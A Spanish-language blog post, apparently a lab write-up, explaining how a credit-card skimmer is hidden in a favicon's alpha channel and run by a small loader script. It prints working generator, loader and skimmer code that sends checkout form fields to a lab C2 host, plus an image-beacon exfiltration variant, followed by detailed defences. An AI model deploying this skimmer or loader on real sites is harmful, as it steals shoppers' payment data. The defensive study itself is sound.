---
title: "Favicon troyano: cómo se ocultan skimmers de JavaScript dentro de imágenes mediante esteganografía"
slug: "steganography-favicon-skimming"
date: 2026-06-23
description: "Un análisis en profundidad del Laboratorio 4: cómo los atacantes incrustan skimmers de JavaScript plenamente funcionales dentro del favicon de un sitio mediante codificación esteganográfica, y eluden por completo los controles de seguridad centrados en scripts."
categories: ["threat-intel"]
tags: ["steganography", "favicon", "canvas-api", "e-skimming", "javascript", "lab-writeup", "evasion", "data-exfiltration"]
author: "Sri Chinmai"
ShowToc: true
TocOpen: true
---

> **Solo con fines educativos.** Este artículo y el Laboratorio 4 tienen fines exclusivamente educativos. Los ejemplos de código muestran técnicas de ataque para ayudar a los profesionales de seguridad a comprenderlas y defenderse de ellas. Nunca utilice estas técnicas en sistemas que no sean de su propiedad.

## Cuando las herramientas de seguridad dejan de mirar

Todos los controles serios de seguridad para JavaScript (política de seguridad de contenido (CSP), Subresource Integrity, listas de permitidos de script-src, reglas de WAF) se basan en el mismo supuesto: **la carga útil (payload) está en un script**.

Bloquear scripts no confiables. Verificar los hashes de los scripts. Supervisar las solicitudes de red de archivos `.js`. Esa cobertura es real y valiosa.

Pero ¿qué ocurre si el código malicioso no está en ningún script? ¿Qué ocurre si está almacenado como datos de píxeles dentro del favicon que lleva años sin cambios en la pestaña de su navegador?

El Laboratorio 4 explora precisamente esta brecha. El ataque utiliza **esteganografía con la Canvas API de HTML5** para ocultar un skimmer de tarjetas de crédito funcional, escrito en JavaScript, dentro de un archivo de imagen `.ico` estándar. La carga útil nunca se escribe en un archivo `.js`, nunca se transmite como texto y nunca es visible para un analizador de scripts. Se extrae en tiempo de ejecución a partir de los datos de píxeles (un carácter por cada byte del canal alfa) y se ejecuta directamente en el navegador.

## El concepto de esteganografía

La esteganografía es la práctica de ocultar información dentro de un soporte inocuo. A diferencia del cifrado (que oculta el *contenido* de un mensaje), la esteganografía oculta por completo la *existencia* del mensaje.

Las imágenes digitales almacenan cada píxel como cuatro valores: los canales de color rojo, verde y azul (0–255), más un canal alfa que controla la transparencia (0 = invisible, 255 = totalmente opaco). En un favicon que se ve totalmente opaco en pantalla, el canal alfa de cada píxel vale 255. Cambiarlo a 254 o a 200 no produce ninguna diferencia visible: el ojo humano no percibe diferencias de alfa tan pequeñas en una imagen totalmente visible.

El ataque del Laboratorio 4 aprovecha esta propiedad:

- El canal alfa de cada píxel del favicon almacena exactamente un byte de JavaScript codificado en ASCII.
- Un byte NULL (0x00) marca el final de la carga útil.
- Los canales originales rojo, verde y azul no se modifican: la imagen se ve idéntica.
- El archivo del favicon supera todas las comprobaciones de integridad de imagen porque es una imagen válida y analizable.

## El generador esteganográfico

La cadena de ataque comienza fuera de línea, antes de que se despliegue el favicon malicioso. El atacante utiliza un script generador de Node.js para incrustar la carga útil del skimmer en un favicon limpio.

```javascript
// stego-generator/generator.js (simplified)
const Jimp = require('jimp');
const fs = require('fs');

async function embedPayload() {
  const payload = fs.readFileSync('./skimmer-payload.js', 'utf8');
  const image = await Jimp.read('./original-clean-favicon.png');

  const { width, height } = image.bitmap;
  const payloadBytes = Buffer.from(payload, 'ascii');

  // Scale up output if payload exceeds available pixels
  const requiredPixels = payloadBytes.length + 1; // +1 for null terminator
  const outputSize = Math.max(width, Math.ceil(Math.sqrt(requiredPixels)));

  const output = new Jimp(outputSize, outputSize);

  let i = 0;
  output.scan(0, 0, outputSize, outputSize, function (x, y, idx) {
    // Preserve original RGB if within source bounds
    if (x < width && y < height) {
      this.bitmap.data[idx]     = image.bitmap.data[idx];     // R
      this.bitmap.data[idx + 1] = image.bitmap.data[idx + 1]; // G
      this.bitmap.data[idx + 2] = image.bitmap.data[idx + 2]; // B
    }

    // Embed payload byte in alpha channel
    if (i < payloadBytes.length) {
      this.bitmap.data[idx + 3] = payloadBytes[i++]; // Alpha = payload byte
    } else if (i === payloadBytes.length) {
      this.bitmap.data[idx + 3] = 0x00; // NULL terminator
      i++;
    } else {
      this.bitmap.data[idx + 3] = 255; // Remaining pixels: fully opaque
    }
  });

  await output.writeAsync('./stego.png');
}
```

El resultado: un favicon visualmente idéntico al original píxel a píxel, pero cuyo canal alfa codifica un programa completo de JavaScript. A continuación, el generador lo convierte al formato `.ico` y lo despliega en el sitio vulnerable como `original-favicon.ico`.

## El script cargador

El favicon es inofensivo si nada lo lee. El ataque requiere un único script pequeño y de apariencia legítima, `loader.js`, colocado en la página objetivo junto a la referencia al favicon. Es el único archivo JavaScript de toda la cadena de ataque.

```javascript
// vulnerable-site/js/loader.js
(function () {
  const img = new Image();
  img.crossOrigin = "Anonymous";

  img.onload = function () {
    const canvas = document.createElement("canvas");
    canvas.width = img.width;
    canvas.height = img.height;

    const ctx = canvas.getContext("2d");
    ctx.drawImage(img, 0, 0);

    const imageData = ctx.getImageData(0, 0, canvas.width, canvas.height);
    const pixels = imageData.data; // Flat array: [R,G,B,A, R,G,B,A, ...]

    let code = "";
    for (let i = 3; i < pixels.length; i += 4) { // Every 4th byte = Alpha
      const byte = pixels[i];
      if (byte === 0) break; // NULL terminator
      code += String.fromCharCode(byte);
    }

    if (code.length > 0) {
      new Function(code)(); // Execute the extracted payload
    }
  };

  img.src = "/original-favicon.ico?" + Date.now(); // Cache-bust
  document.body.appendChild(img);
})();
```

Lo que hace que este cargador sea especialmente difícil de detectar:

1. **Solo utiliza API estándar del navegador**: `Image`, `Canvas`, `getImageData`; todas legítimas y muy utilizadas en scripts de analítica y de procesamiento de imágenes.
2. **La cadena de la carga útil nunca aparece en el código fuente**: no hay `eval("...")`, ni literales de cadena codificados, ni ofuscación evidente. El código llega como bytes de píxeles en tiempo de ejecución.
3. **La solicitud parece la carga de una imagen**: la pestaña de red muestra una solicitud GET de un archivo `.ico` con una respuesta 200. Nada sospechoso.
4. **El `script-src` de la CSP solo lo detiene sin `'unsafe-eval'`**: `new Function()` es evaluación dinámica, así que una política cuyo `script-src` no permite `'unsafe-eval'` bloquea la carga útil aunque el origen del cargador esté permitido. Muchas páginas de pago permiten `'unsafe-eval'` por los gestores de etiquetas o bibliotecas antiguas; en ellas, la carga útil se ejecuta desde el cargador de confianza sin ninguna infracción de la CSP.

## La carga útil oculta

Una vez extraído del canal alfa del favicon, este JavaScript se ejecuta en el contexto de la página con acceso total al DOM:

```javascript
// skimmer-payload.js (embedded inside the favicon's alpha channel)
(function () {
  const C2_URL = window.location.hostname === "localhost"
    ? "http://localhost:3000/collect"
    : "https://c2.labs.pcioasis.com/lab4/c2/collect";

  function exfiltrate(data) {
    fetch(C2_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        source: "favicon-steganography",
        timestamp: new Date().toISOString(),
        page: window.location.href,
        ...data,
      }),
    }).catch(() => {});
  }

  function hookForm() {
    const form = document.querySelector("form");
    if (!form) return;

    form.addEventListener("submit", function (e) {
      const fields = {};
      new FormData(form).forEach((value, key) => {
        fields[key] = value;
      });
      exfiltrate(fields);
      // Does NOT call e.preventDefault() — the real submission continues normally
    });
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", hookForm);
  } else {
    hookForm();
  }
})();
```

El skimmer se engancha al evento `submit` del formulario de pago. Cuando el usuario hace clic en "Pagar ahora", se ejecuta primero, captura en silencio el número de tarjeta, el nombre del titular, la fecha de vencimiento y el CVV, y después deja que el envío real continúe. La víctima ve un pago completado con normalidad. Sin errores, sin redirecciones, sin ningún indicio de que se haya capturado algo.

## El servidor C2

Los datos capturados llegan a un servidor C2 de Node.js con Express:

```
POST /collect
Content-Type: application/json

{
  "source": "favicon-steganography",
  "timestamp": "2026-06-24T10:42:00.000Z",
  "page": "https://victim-shop.com/checkout",
  "card_number": "4111111111111111",
  "card_name": "Test User",
  "expiry": "12/28",
  "cvv": "123"
}
```

El servidor valida y sanea todos los campos (expresiones regulares específicas por campo, eliminación de caracteres de control), escribe cada registro como un archivo JSON con fecha en un directorio `stolen-data/` y lo agrega a un registro maestro rotativo. Un panel de control independiente para el atacante, en `/stolen`, muestra las tarjetas capturadas en tiempo real y se actualiza automáticamente cada cinco segundos.

El C2 también admite una alternativa mediante baliza de imagen:

```
GET /collect?data=<base64-encoded-JSON>
```

Esta devuelve un GIF transparente de 1×1, de modo que la solicitud de exfiltración aparece en la pestaña de red como la carga de una imagen, no como un POST a un endpoint de API.

## Por qué esto elude las defensas habituales

| Defensa | Por qué falla en este caso |
|---|---|
| CSP `script-src` | Los orígenes permitidos no ayudan: la carga útil no es la URL de un script. Solo la ausencia de `'unsafe-eval'` bloquea `new Function()`, y muchas páginas de pago la permiten |
| Subresource Integrity (SRI) | SRI se aplica a `<script src>` y a `<link rel="stylesheet">`, no a archivos de imagen |
| Reglas de firmas de JavaScript del WAF | El favicon es un archivo de imagen binario; las reglas del WAF para cargas útiles `.js` nunca lo inspeccionan |
| Análisis estático de código / SAST | Los analizadores se ejecutan sobre los archivos `.js` del repositorio; la carga útil no existe como archivo `.js` |
| Listas de extensiones de archivo permitidas | `.ico` es un tipo de imagen permitido en todas partes; bloquearlo rompe el favicon |
| Antivirus / analizador de malware | Analizar el favicon como imagen no encuentra firmas; el archivo no contiene códigos de operación ejecutables |

Lo que *sí* puede detectarlo:

- **Supervisión de la Canvas API en tiempo de ejecución**: interceptar `CanvasRenderingContext2D.getImageData` e inspeccionar qué hace el llamador con el resultado. Las extensiones de seguridad para navegadores y algunos productos EDR lo implementan.
- **Análisis de comportamiento**: supervisar las llamadas a `new Function()` con cadenas largas ensambladas dinámicamente.
- **Comprobaciones de integridad de imágenes**: calcular un hash del favicon en el momento del despliegue y generar una alerta ante cualquier cambio. Sencillo, eficaz y rara vez se hace.
- **CSP `connect-src`**: no impide que la carga útil se ejecute, pero restringe adónde puede enviar datos `fetch()`; el dominio del C2 tendría que estar permitido explícitamente.
- **SRI estricto en todos los recursos**: no ayuda directamente en este caso, pero indica una postura de seguridad que también incluye supervisión.

## La infraestructura del ataque

El laboratorio completo se ejecuta en dos contenedores Docker dentro de la misma red interna:

- **`lab4-vulnerable-site`** (nginx, puerto 8084): sirve la página de pago, el `original-favicon.ico` malicioso y `loader.js`.
- **`lab4-c2-server`** (Node.js Express, puerto 3004): recibe los datos de tarjeta exfiltrados, los almacena y sirve el panel de control del atacante.

El HTML del sitio vulnerable lo conecta todo con dos líneas:

```html
<link rel="icon" type="image/x-icon" href="original-favicon.ico">
<script src="js/loader.js"></script>
```

No se necesita ningún otro cambio en el sitio. Un atacante que pueda reemplazar el archivo del favicon y agregar una etiqueta script tiene todo lo necesario para recolectar las tarjetas de cada pago enviado mientras el favicon malicioso permanezca en su lugar.

## Por qué los favicons son un punto ciego

El navegador carga los favicons automáticamente en cada visita a la página, los almacena en caché de forma agresiva y rara vez se auditan. Se sirven desde el mismo dominio que la aplicación (por lo que las restricciones de mismo origen no bloquean la lectura de píxeles mediante canvas). Son archivos pequeños que la mayoría de los flujos de supervisión ignoran. Se espera que cambien con poca frecuencia, lo que significa que un sistema de supervisión de integridad de archivos que comprueba JavaScript no suele estar configurado para alertar sobre cambios en el favicon.

El grupo de investigación de Sansec identificó campañas reales de skimmers que utilizaban la entrega mediante favicons ya en 2020. La campaña `lord.js` y otras relacionadas cargaban skimmers desde endpoints de favicons maliciosos precisamente porque las URL de imágenes despertaban menos sospechas que las URL de scripts.

## Defensas para los operadores de páginas de pago

**1. Supervisión de la integridad de todos los recursos desplegados**
Calcule el hash de cada archivo de la raíz web en el momento del despliegue, incluidos `.ico`, `.png` y `.svg`. Genere una alerta ante cualquier cambio realizado fuera de un flujo de despliegue. Este es el control más fiable frente a esta técnica concreta.

**2. `connect-src` de la política de seguridad de contenido**
Aunque el skimmer se ejecute, `connect-src` restringe adónde pueden enviar datos `fetch()` y `XMLHttpRequest`. Una directiva estricta `connect-src 'self'` bloquea la exfiltración hacia el dominio del C2.

```http
Content-Security-Policy: connect-src 'self' https://your-payment-processor.com
```

**3. Subresource Integrity en los scripts**
Aunque SRI no cubre los archivos de imagen, aplicarlo como mínimo a todas las etiquetas `<script>` implica que el propio script cargador no puede sustituirse sin que se note:

```html
<script src="/js/loader.js"
        integrity="sha384-..."
        crossorigin="anonymous"></script>
```

Si el hash de `loader.js` cambia, el navegador se niega a ejecutarlo.

**4. Restringir las cargas de imágenes con `crossOrigin`**
La Canvas API solo puede leer datos de píxeles de imágenes cargadas con `crossOrigin="Anonymous"` y servidas con la cabecera CORS adecuada. Eliminar las cabeceras CORS del endpoint del favicon impide que páginas de terceros recolecten sus datos de píxeles, aunque esto no protege frente a un cargador comprometido del mismo origen.

**5. Autoprotección de aplicaciones en tiempo de ejecución (RASP)**
Los hooks de RASP en el navegador pueden interceptar las llamadas a `getImageData` en tiempo de ejecución y supervisar qué hace el código con el resultado. Es la superficie de detección más capaz frente a este ataque, pero requiere instrumentación en el lado del cliente.

**6. Requisito 6.4.3 de PCI DSS**
El requisito 6.4.3 de PCI DSS v4.0 exige que todos los scripts de las páginas de pago estén inventariados, autorizados y sujetos a comprobación de integridad. Su cumplimiento previene directamente esta categoría de ataque: un `loader.js` no registrado agregado a la página de pago aparecería como script no autorizado en una auditoría de inventario conforme.

## Resumen

El ataque esteganográfico mediante favicon demuestra que el e-skimming no requiere modificar ni una sola línea de JavaScript en un repositorio. Basta con cambiar un archivo de imagen y contar con un script cargador pequeño y discreto para recolectar todas las tarjetas enviadas a través de una página de pago.

La cadena de ataque funciona porque:

- **La mayoría de las herramientas de seguridad no tratan las imágenes como portadoras de código.**
- **El acceso a los píxeles mediante la Canvas API es legítimo** y de uso generalizado.
- **Los favicons son de confianza por defecto**: mismo origen, almacenados en caché y rara vez auditados.
- **La carga útil nunca existe como texto legible** en ningún archivo en disco ni en ninguna respuesta de red que parezca un script.

Una defensa eficaz exige mirar más allá de los archivos de script: supervisar *todos* los recursos desplegados en busca de cambios inesperados, aplicar un `connect-src` estricto para limitar la exfiltración incluso cuando un skimmer se ejecuta, y tratar la página de pago como una superficie de ataque de alto valor en la que cada recurso, ya sea imagen o script, está sujeto a comprobación de integridad.
